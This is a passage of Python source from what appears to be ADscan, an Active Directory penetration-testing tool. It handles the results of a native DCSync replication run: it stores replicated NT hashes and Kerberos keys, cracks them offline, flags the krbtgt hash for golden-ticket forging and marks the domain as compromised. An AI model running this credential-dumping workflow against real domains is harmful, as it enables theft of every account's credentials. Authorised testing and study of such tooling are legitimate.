        if classify_dcsync_failure(_raised_texts) is DcsyncFailure.AUTH_REJECTED:
            return {
                "krbtgt": False,
                "tier0_count": 0,
                "total": 0,
                "vantage_unreachable": False,
                "auth_rejected": True,
                "auth_rejection_detail": dcsync_auth_rejection_detail(_raised_texts) or "",
                "failure_class": DcsyncFailure.AUTH_REJECTED.value,
            }
        return None

    elapsed = time.monotonic() - start_time
    display.stop_credential_stream()
    # Only classify a terminal replication cause when the run recovered nothing
    # AND the stream surfaced errors — so a partial/clean haul renders unchanged.
    _dcsync_failure = (
        classify_dcsync_failure(_stream_error_texts)
        if (not raw_credentials and _stream_error_texts)
        else None
    )
    _auth_rejection_detail = (
        dcsync_auth_rejection_detail(_stream_error_texts)
        if _dcsync_failure is DcsyncFailure.AUTH_REJECTED
        else None
    )
    display.dcsync_summary(
        total=len(raw_credentials),
        privileged_count=len(privileged_accounts),
        aes_count=len(aes_credentials),
        has_krbtgt=krbtgt_found,
        host=pdc_hostname or pdc_ip,
        elapsed=elapsed,
        dcsync_failure=_dcsync_failure,
        machine_account_count=machine_accounts_shown,
    )

    if errors_seen > 0:
        _stream_errors_lower = " ".join(_stream_error_types).lower()
        _is_network_block = "timeout" in _stream_errors_lower
        if _is_network_block:
            # Client-facing coverage declaration. This is the ONE seam that
            # observed the dynamic range stay silent, so it is where the record
            # belongs. It is NOT a configuration close: what was measured is
            # ADscan's own reach, not the DC's filtering policy, and the
            # replication rights the step rested on were read from the directory
            # and stand regardless. Without this the client reads a failed
            # replication attempt as reassurance. SSOT:
            # adscan_core.reporting.vantage_coverage.
            from adscan_core.reporting.vantage_coverage import PROTOCOL_DRSUAPI
            from adscan_internal.services.vantage_coverage_recording import (
                record_unexercisable_privilege,
            )

            record_unexercisable_privilege(
                shell,
                domain,
                protocol=PROTOCOL_DRSUAPI,
                holder=username,
                host=pdc_hostname or pdc_ip or "",
                reachable_ports="135",
                unreachable_ports="49152-65535",
            )
            # tui-design: semantic color + glyph — amber ⚠ (network constraint)
            # not crimson ✗ (permission error). Contextual intelligence: distinguish
            # "not an ADscan bug" from "operator needs to fix rights".
            # impeccable: verdict-first, no hedging, actionable.
            from rich.console import Group as _Group
            from rich.panel import Panel as _Panel
            from rich.text import Text as _Text
            from adscan_core.theme import COLOR_AMBER, COLOR_MUTED
            _diag = _Group(
                _Text.from_markup(
                    f"[bold {COLOR_AMBER}]⚠  DRSUAPI dynamic ports unreachable[/bold {COLOR_AMBER}]"
                ),
                _Text(""),
                _Text.from_markup(
                    f"[{COLOR_MUTED}]DRSUAPI (MS-DRSR) is TCP-only — it uses dynamic RPC ports\n"
                    f"(49152-65535) discovered via the endpoint mapper on port 135.\n"
                    f"Those ports are not reachable from this host to the DC.[/{COLOR_MUTED}]"
                ),
                _Text(""),
                _Text.from_markup(
                    f"[bold]DC[/bold]      {mark_sensitive(pdc_hostname or pdc_ip, 'hostname')}\n"
                    f"[bold]Port 135[/bold]  reachable (EPM responded)\n"
                    f"[bold]Ports 49152+[/bold]  [bold {COLOR_AMBER}]filtered[/bold {COLOR_AMBER}] (timeout after "
                    f"{errors_seen} attempt(s))"
                ),
                _Text(""),
                _Text.from_markup(
                    f"[{COLOR_MUTED}]This is a network constraint, not an ADscan bug or a\n"
                    f"permissions error. DCSync works correctly in production\n"
                    f"domain networks where those ports are accessible.\n\n"
                    f"[bold]Fix:[/bold] verify that ports 49152-65535 are open from\n"
                    f"this host to {mark_sensitive(pdc_hostname or pdc_ip, 'hostname')} (check host/network firewall).\n"
                    f"In restricted VPNs (HTB, some audits) only well-known\n"
                    f"ports are routed — DCSync is not possible from there.[/{COLOR_MUTED}]"
                ),
            )
            from adscan_core.output._state import get_console as _gc
            _gc().print(_Panel(
                _diag,
                title=f"[bold {COLOR_AMBER}]DCSync blocked by network[/bold {COLOR_AMBER}]",
                title_align="left",
                border_style=COLOR_AMBER,
                padding=(1, 2),
            ))
        else:
            print_warning(f"DCSync native: {errors_seen} stream error(s) encountered.")

    if not raw_credentials:
        if errors_seen > 0 and "timeout" in " ".join(_stream_error_types).lower():
            _no_cred_reason = (
                "Dynamic RPC ports (49152-65535) unreachable. "
                "DCSync requires open access to the DC's dynamic port range."
            )
        elif _dcsync_failure is DcsyncFailure.AUTH_REJECTED:
            # The sign-in was refused before the replication interface was
            # bound: nothing about the account's replication rights was tested,
            # so "check DCSync rights" would send the operator to the wrong fix.
            _no_cred_reason = (
                "The domain controller rejected the sign-in as "
                f"{mark_sensitive(username, 'user')} ({_auth_rejection_detail}) "
                "before any replication was requested."
            )
            print_warning(_no_cred_reason)
        else:
            _no_cred_reason = (
                f"{errors_seen} stream error(s). Check DCSync rights on "
                f"{mark_sensitive(username, 'user')}."
                if errors_seen > 0
                else None
            )
        if not ("timeout" in " ".join(_stream_error_types).lower() and errors_seen > 0):
            print_warning(
                f"No credentials returned by native DCSync for domain {marked_domain}."
            )
        _offer_machine_account_dump_fallback(
            shell, domain, failure_reason=_no_cred_reason
        )
        # ``vantage_unreachable`` tells the calling attack step WHY nothing came
        # back. Without it the step's only honest-looking reading of an empty
        # result is "the acting principal lacks replication rights", which is
        # false when the replication port range was never reachable, and which
        # would be recorded as the step's cause.
        return {
            "krbtgt": False,
            "tier0_count": 0,
            "total": 0,
            "vantage_unreachable": bool(
                errors_seen > 0
                and "timeout" in " ".join(_stream_error_types).lower()
            ),
            # ``auth_rejected`` is the other cause the calling step cannot guess
            # from an empty result: the domain controller refused the sign-in, so
            # no replication was requested and the principal's rights are untested.
            "auth_rejected": _dcsync_failure is DcsyncFailure.AUTH_REJECTED,
            "auth_rejection_detail": _auth_rejection_detail or "",
            "failure_class": _dcsync_failure.value if _dcsync_failure else "",
        }

    # ------------------------------------------------------------------ #
    # 3. Post-processing pipeline (credential persistence + cracking + display)
    # ------------------------------------------------------------------ #
    verify_credential = target_user.casefold() != "all"
    creds_to_persist: List[Tuple[str, str]] = []
    display_rows: List[Dict[str, str]] = []

    # Inside an attack-path step, recovering the passwords behind the
    # replicated hashes is the step's follow-up (it can take minutes; the
    # replication took under a second), so the targeted branch stores the
    # hashes and hands the cracking off below. Outside a step it cracks here,
    # exactly as before.
    from adscan_internal.services.attack_path_execution_run import (  # noqa: PLC0415
        get_active_execution_run,
        store_then_crack_after_step,
    )

    _active_run = get_active_execution_run(shell)
    crack_after_step = _active_run is not None and _active_run.can_defer_followup()
    if verify_credential:
        for acct, nt in raw_credentials:
            md = mark_sensitive(domain, "domain")
            mu = mark_sensitive(acct, "user")
            mh = mark_sensitive(nt, "password")
            print_success(f"Found credential: {md}/{mu} with hash {mh}")

        for acct, nt in raw_credentials:
            cred_to_store = nt
            if not crack_after_step:
                try:
                    cred_to_store, _ = shell._handle_hash_cracking(domain, acct, nt)
                except Exception:
                    cred_to_store = nt
            creds_to_persist.append((acct, cred_to_store))
    else:
        from adscan_internal.cli.creds import add_credentials_batch
        from adscan_internal.services.credentials import CredentialMetadata

        # Build per-user metadata up-front so add_credentials_batch can
        # persist privilege-role + Kerberos-key material centrally,
        # rather than every credential source re-implementing tagging.
        metadata_by_user: dict[str, CredentialMetadata] = {}
        for sec in raw_secrets_for_meta:
            try:
                user = (getattr(sec, "username", "") or "").strip()
                if not user:
                    continue
                kkeys = tuple(getattr(sec, "kerberos_keys", ()) or ())
                metadata_by_user[user.lower()] = CredentialMetadata(
                    aes256_key=(getattr(sec, "aes256_key", None) or None),
                    aes128_key=(getattr(sec, "aes128_key", None) or None),
                    kerberos_keys=kkeys,
                )
            except Exception as exc:  # noqa: BLE001
                telemetry.capture_exception(exc)
                print_exception(exception=exc)

        _batch_kwargs: dict[str, Any] = {
            "verify_credential": False,
            "prompt_for_user_privs_after": False,
            "ensure_fresh_kerberos_ticket": False,
            "ui_silent": False,
            "metadata_by_user": metadata_by_user,
        }
        # The replicated hashes are the step's result: store them now, so the
        # domain-compromise promotion below (and anything it queues) finds the
        # Tier-0 credentials whatever happens to the cracking.
        creds_to_persist = add_credentials_batch(
            shell=shell,
            domain=domain,
            credentials=raw_credentials,
            skip_hash_cracking=True,
            # Full DRSUAPI replication (DCSync-All): krbtgt + every user's hash.
            # Tag the provenance so the Compromised Credentials views (web card,
            # report, `creds show`) attribute each account to DCSync instead of
            # rendering an empty/"via unknown" method.
            credential_origin="dcsync",
            **_batch_kwargs,
        )
        # Recovering the passwords behind those hashes is a follow-up of the
        # replication, not part of it: it can take minutes (a budgeted local
        # wordlist attack) while the replication took under a second. Inside
        # an attack-path step it runs once the step's outcome is reported, so
        # the step never reads as running while the hashes are cracked; outside
        # one it runs right here, as it always did.
        _replicated = list(raw_credentials)

        def _recover_replicated_passwords() -> None:
            from adscan_internal.cli.creds import (  # noqa: PLC0415
                resolve_credential_pairs_for_batch,
            )

            recovered_from: dict[str, str] = {}
            resolved = resolve_credential_pairs_for_batch(
                shell,
                credentials=_replicated,
                domain=domain,
                skip_hash_cracking=False,
                offline_crack_outcome=recovered_from,
            )
            recovered = [
                (user, secret)
                for user, secret in resolved
                if str(user).lower() in recovered_from
            ]
            if recovered:
                add_credentials_batch(
                    shell=shell,
                    domain=domain,
                    credentials=recovered,
                    skip_hash_cracking=True,
                    offline_crack_sources=recovered_from,
                    credential_origin="dcsync",
                    **_batch_kwargs,
                )
            _render_dcsync_batch_cracking_summary(
                shell=shell,
                domain=domain,
                credentials=resolved,
                enabled_hint=dict(enabled_by_account),
                rid_hint=dict(rid_by_account),
            )
            if recovered:
                try:
                    from adscan_internal.services.dcsync_inventory_persistence import (  # noqa: PLC0415
                        write_dcsync_dump_file,
                    )

                    write_dcsync_dump_file(
                        shell,
                        domain=domain,
                        raw_credentials=_replicated,
                        plaintext_recovered_users=[user for user, _ in recovered],
                        sid_by_account=sid_by_account,
                    )
                except Exception as _inv_exc:  # noqa: BLE001
                    telemetry.capture_exception(_inv_exc)
                    print_exception(exception=_inv_exc)

        from adscan_internal.services.attack_path_execution_run import (  # noqa: PLC0415
            run_after_step_settles,
        )
        from adscan_core.reporting.attack_path_execution_events import (  # noqa: PLC0415
            FOLLOWUP_OFFLINE_PASSWORD_RECOVERY,
        )

        run_after_step_settles(
            shell, FOLLOWUP_OFFLINE_PASSWORD_RECOVERY, _recover_replicated_passwords
        )
        try:
            created_domain_reuse_edges = _record_dcsync_domain_password_reuse(
                shell,
                domain=domain,
                credentials=raw_credentials,
            )
            if created_domain_reuse_edges > 0:
                md = mark_sensitive(domain, "domain")
                print_info(
                    f"Recorded {created_domain_reuse_edges} DomainPassReuse context step(s) "
                    f"from DCSync-All credentials in {md}."
                )
        except Exception as exc:  # noqa: BLE001
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            md = mark_sensitive(domain, "domain")
            print_warning(
                f"Failed to persist DomainPassReuse context steps from DCSync-All credentials in {md}; continuing."
            )

    # Surface disabled accounts in the summary panel so the operator sees them
    # even though the picker will filter them out at consumption time.
    # krbtgt is excluded from this count — its ACCOUNTDISABLE bit is set by
    # Microsoft design and the account is operationally active.
    disabled_count = sum(
        1
        for acct_key, v in enabled_by_account.items()
        if not v and acct_key != "krbtgt" and rid_by_account.get(acct_key) != 502
    )
    if disabled_count > 0:
        print_info(
            f"   {disabled_count} of {len(enabled_by_account)} extracted accounts "
            "are disabled (filtered from credential picker)"
        )

    for acct, cred_value in creds_to_persist:
        display_rows.append(
            {
                "User": mark_sensitive(acct, "user"),
                "Credential": mark_sensitive(cred_value, "password"),
            }
        )

    # Show the credential table immediately after the success banner so it
    # appears as part of the DCSync narrative — before promote_to_pwned fires
    # the post-compromise flow (which may trigger flag collection and push this
    # output after the flags panel).
    count = len(display_rows)
    if count == 0:
        print_info("No credentials were stored for this DCSync run.")
    else:
        from adscan_internal.services.exploitation.dump_display import (
            ACID_GREEN as _ACID_GREEN_S,
            AMBER as _AMBER_S,
            LAVA as _LAVA_S,
            MUTED as _MUTED_S,
        )
        _priv_count = len(privileged_accounts)
        _aes_count = len(aes_credentials)

        _s_line1 = _RichText()
        _s_line1.append("  Accounts replicated  ", style=_MUTED_S)
        _s_line1.append(str(count), style=f"bold {_ACID_GREEN_S}")

        _s_line2 = _RichText()
        _s_line2.append("  Privileged accounts  ", style=_MUTED_S)
        _s_line2.append(str(_priv_count), style=f"bold {_AMBER_S}")

        _s_line3 = _RichText()
        _s_line3.append("  AES256 keys captured ", style=_MUTED_S)
        _s_line3.append(str(_aes_count), style=_MUTED_S)

        _s_krbtgt = _RichText()
        if krbtgt_found:
            _s_krbtgt.append("  krbtgt hash obtained ", style=_MUTED_S)
            _s_krbtgt.append("YES", style=f"bold {_LAVA_S}")
            _s_krbtgt.append("  (golden ticket forging possible)", style=_MUTED_S)

        _success_body = _RichGroup(
            _RichText(""),
            _s_line1,
            _s_line2,
            _s_line3,
            *((_RichText(""), _s_krbtgt) if krbtgt_found else ()),
            _RichText(""),
        )
        print_panel(
            _success_body,
            title=f"[bold white on {_ACID_GREEN_S}] DCSync Complete [/bold white on {_ACID_GREEN_S}]",
            border_style=_ACID_GREEN_S,
            expand=False,
        )

        if verify_credential and count <= 10:
            print_info_table(
                display_rows,
                ["User", "Credential"],
                title=f"Extracted credentials for domain {mark_sensitive(domain, 'domain')}",
            )

    # Persist credentials into the workspace store BEFORE calling
    # promote_to_pwned.  promote_to_pwned fires _flush_ctf_post_compromise_queue
    # which calls pick_credential_for_local_admin to choose the best credential
    # for flag collection.  If add_credential runs after promote_to_pwned (the
    # old order), the just-extracted Administrator/krbtgt hash is not yet in the
    # map and the picker falls back to a lower-privilege account (wrong creds →
    # ACCESS_DENIED on C$).  Calling add_credential first ensures the picker
    # finds the DA credential and uses it for flags.
    if verify_credential:
        from adscan_internal.cli.creds import add_credential as _add_credential  # noqa: PLC0415

        def _persist_replicated(acct: str, secret: str, *, cracked_from: str | None = None) -> None:
            _add_credential(
                shell=shell,
                domain=domain,
                user=acct,
                cred=secret,
                skip_hash_cracking=True,
                verify_credential=True,
                # DCSync already announced the credential — suppress the
                # duplicate verification panel and TGT-generation messages.
                ui_silent=True,
                credential_origin="dcsync",
                offline_crack_source_hash=cracked_from,
            )

        def _crack_and_persist(acct: str, nt: str) -> None:
            try:
                recovered, still_hash = shell._handle_hash_cracking(domain, acct, nt)
            except Exception:  # noqa: BLE001 - the stored hash stays usable
                return
            if not still_hash and recovered and recovered != nt:
                _persist_replicated(acct, recovered, cracked_from=nt)

        for acct, cred_value in creds_to_persist:
            try:
                if crack_after_step:
                    store_then_crack_after_step(
                        shell,
                        secrets=[cred_value],
                        store_without_cracking=functools.partial(
                            _persist_replicated, acct, cred_value
                        ),
                        store_and_crack=functools.partial(
                            _crack_and_persist, acct, cred_value
                        ),
                    )
                else:
                    _persist_replicated(acct, cred_value)
            except Exception as _ac_exc:  # noqa: BLE001
                telemetry.capture_exception(_ac_exc)
                print_exception(exception=_ac_exc)

    # A full ("all") DRSUAPI walk just replicated the entire NTDS — record it
    # (SSOT marker consumed by the CTF + audit post-compromise pipelines) so the
    # full "all" dump runs EXACTLY ONCE. Set BEFORE the promote_to_pwned calls
    # below fire the post-compromise hook, so that hook sees the flag and skips
    # a redundant re-dump. A targeted dump (``target_users`` set, e.g. the
    # ESC8→DC path extracting just the DA) never sets it, so post-compromise
    # still replicates everything once a DA credential is in hand.
    if not target_users and raw_credentials:
        from adscan_internal.services.domain_compromise_promotion import (
            mark_full_ntds_replicated,
        )

        # ``username`` is the principal this DRSUAPI walk authenticated as. It
        # is what names the DCSync attack-graph edge to mark when no attack-path
        # step is executing, so the proof lands on the grant ADscan actually
        # replicated through instead of on every principal holding the right.
        mark_full_ntds_replicated(shell, domain, executed_as=username)

    # Screenshot moment: krbtgt hash extracted = full domain compromise.
    # Augments (does not replace) the print_success above so logs stay
    # backwards-compatible.
    if krbtgt_found:
        try:
            from adscan_core.rich_output_collection import print_da_owned_card

            krbtgt_nt = ""
            for _acct, _nt in raw_credentials:
                if _acct.lower() == "krbtgt":
                    krbtgt_nt = _nt
                    break
            evidence_lines: list[str] = ["Hash extracted via native DCSync (DRSUAPI)"]
            if krbtgt_nt:
                preview = (
                    f"{krbtgt_nt[:8]}…{krbtgt_nt[-4:]}"
                    if len(krbtgt_nt) > 12
                    else krbtgt_nt
                )
                evidence_lines.append(f"NT: {mark_sensitive(preview, 'password')}")
            if "krbtgt" in aes_credentials:
                evidence_lines.append("RC4 + AES256 keys captured")
            evidence_lines.append(
                f"{len(raw_credentials)} accounts replicated "
                f"({len(privileged_accounts)} privileged)"
            )
            print_da_owned_card(
                account="krbtgt",
                domain=domain,
                evidence=evidence_lines,
                method="DCSync (DRSUAPI)",
            )
        except Exception as exc:  # pragma: no cover - presentation must never fail dump
            telemetry.capture_exception(exc)
            print_exception(exception=exc)

    # Domain compromise promotion (pwned SSOT: DA control proven, NOT krbtgt-gated).
    # A successful DRSUAPI replication is only possible for a principal that holds
    # DS-Replication-Get-Changes[-All] — i.e. Domain-Admin-level control of the
    # domain — and returning any Tier-0 secret (krbtgt, the built-in Administrator
    # RID 500, or Domain/Enterprise/Schema Admins RID 512/518/519) confirms full
    # domain compromise. So the EXECUTED dump promotes on proven Tier-0 control,
    # NOT specifically on krbtgt: krbtgt stays valuable (forgeable persistence) and
    # is extracted whenever the dump runs, but it is no longer the CONDITION.
    # (When the operator SKIPS the dump entirely, promotion happens instead at the
    # DCSync attack-STEP terminal off the verified-DA actor — see
    # attack_path_execution._promote_pwned_on_verified_da_dcsync_actor.)
    # Idempotent: a no-op when a different vector (the step-terminal DA check,
    # DA-group membership, NTDS dump) already promoted the domain.
    _dcsync_tier0_rids = {500, 512, 518, 519}
    _dcsync_tier0_extracted = krbtgt_found or any(
        rid_by_account.get(acct.lower()) in _dcsync_tier0_rids
        for acct, _ in raw_credentials
    )
    if _dcsync_tier0_extracted:
        try:
            from adscan_internal.services.domain_compromise_promotion import (
                CompromiseEvidence,
                promote_to_pwned,
            )

            # The promotion hands its (username, credential) to the post-compromise
            # queues, which AUTHENTICATE with it (the cross-domain escalation signs
            # in as that principal). So it carries a principal that can sign in:
            # the built-in Administrator when replicated, else another Tier-0
            # account, else the principal that performed this replication. Never
            # krbtgt: the account is disabled by design (its key forges tickets),
            # and signing in as it is refused by every DC (KDC_ERR_CLIENT_REVOKED,
            # release gate 14.0.0, Audit row).
            from adscan_internal.services.cross_domain_escalation import (  # noqa: PLC0415
                is_signin_principal,
            )

            promote_username = ""
            promote_credential: str | None = None
            for _wanted in (lambda rid: rid == 500, lambda rid: rid in _dcsync_tier0_rids):
                for _a, _n in raw_credentials:
                    if (
                        _n
                        and is_signin_principal(_a)
                        and _wanted(rid_by_account.get(_a.lower()))
                    ):
                        promote_username, promote_credential = _a, _n
                        break
                if promote_username:
                    break
            if not promote_username and is_signin_principal(username) and password:
                promote_username, promote_credential = username, password

            promote_to_pwned(
                shell,
                domain=domain,
                evidence=CompromiseEvidence.DOMAIN_ADMIN_MEMBERSHIP,
                username=promote_username,
                credential=promote_credential,
                evidence_ref="native_dcsync",
            )
        except Exception as _exc:  # noqa: BLE001
            telemetry.capture_exception(_exc)
            print_exception(exception=_exc)

    # ── Persist DCSync dump as workspace inventory artefact ─────────────
    # Drives the web app's DCSync Intelligence KPIs (recovery rate,
    # Tier 0 exposure, password reuse clusters, armed attack paths).
    # Plaintext is never persisted — only the boolean recovery flag.
    try:
        from adscan_internal.services.dcsync_inventory_persistence import (
            write_dcsync_dump_file,
        )

        nt_by_acct = {a.lower(): n for a, n in raw_credentials}
        plaintext_users: list[str] = []
        for acct, cred_value in creds_to_persist:
            stored = str(cred_value or "").strip().lower()
            original_nt = nt_by_acct.get(acct.lower(), "").strip().lower()
            # creds_to_persist may have replaced the NT hash with the
            # cracked plaintext — when the stored value differs from
            # the dumped NT hash, we treat plaintext as recovered.
            if stored and original_nt and stored != original_nt:
                plaintext_users.append(acct)
        write_dcsync_dump_file(
            shell,
            domain=domain,
            raw_credentials=raw_credentials,
            plaintext_recovered_users=plaintext_users,
            sid_by_account=sid_by_account,
        )
    except Exception as _exc:  # noqa: BLE001
        telemetry.capture_exception(_exc)
        print_exception(exception=_exc)
        print_info_debug(f"dcsync-native: inventory dump failed: {_exc}")

    tier0_rids = {500, 512, 518, 519}
    tier0_count = sum(
        1
        for acct, _ in raw_credentials
        if rid_by_account.get(acct.lower()) in tier0_rids
    )
    return {
        "krbtgt": bool(krbtgt_found),
        "tier0_count": int(tier0_count),
        "total": len(raw_credentials),
    }


def _record_dcsync_domain_password_reuse(
    shell: Any,
    *,
    domain: str,
    credentials: list[tuple[str, str]],
) -> int:
    """Record DomainPassReuse context edges from DCSync-All credential material."""
    from adscan_internal.services.attack_graph_service import (
        upsert_domain_password_reuse_edges,
    )

    grouped: dict[str, dict[str, object]] = {}
    for username, credential in credentials:
        user_clean = str(username or "").strip()
        credential_clean = str(credential or "").strip()
        if not user_clean or not credential_clean:
            continue
        key = credential_clean.lower()
        bucket = grouped.setdefault(
            key,
            {"credential": credential_clean, "users": set()},
        )
        users = bucket.get("users")
        if isinstance(users, set):
            users.add(user_clean)

    created_total = 0
    for value in grouped.values():
        users_raw = value.get("users")
        if not isinstance(users_raw, set):
            continue
        usernames = sorted(
            {
                str(user).strip()
                for user in users_raw
                if isinstance(user, str) and str(user).strip()
            },
            key=str.lower,
        )
        if len(usernames) < 2:
            continue
        credential_value = str(value.get("credential") or "").strip()
        if not credential_value:
            continue
        created_total += int(
            upsert_domain_password_reuse_edges(
                shell,
                domain,
                source_usernames=usernames,
                target_usernames=usernames,
                credential=credential_value,
                status="discovered",
                evidence_source="dcsync_all",
            )
            or 0
        )
    return created_total
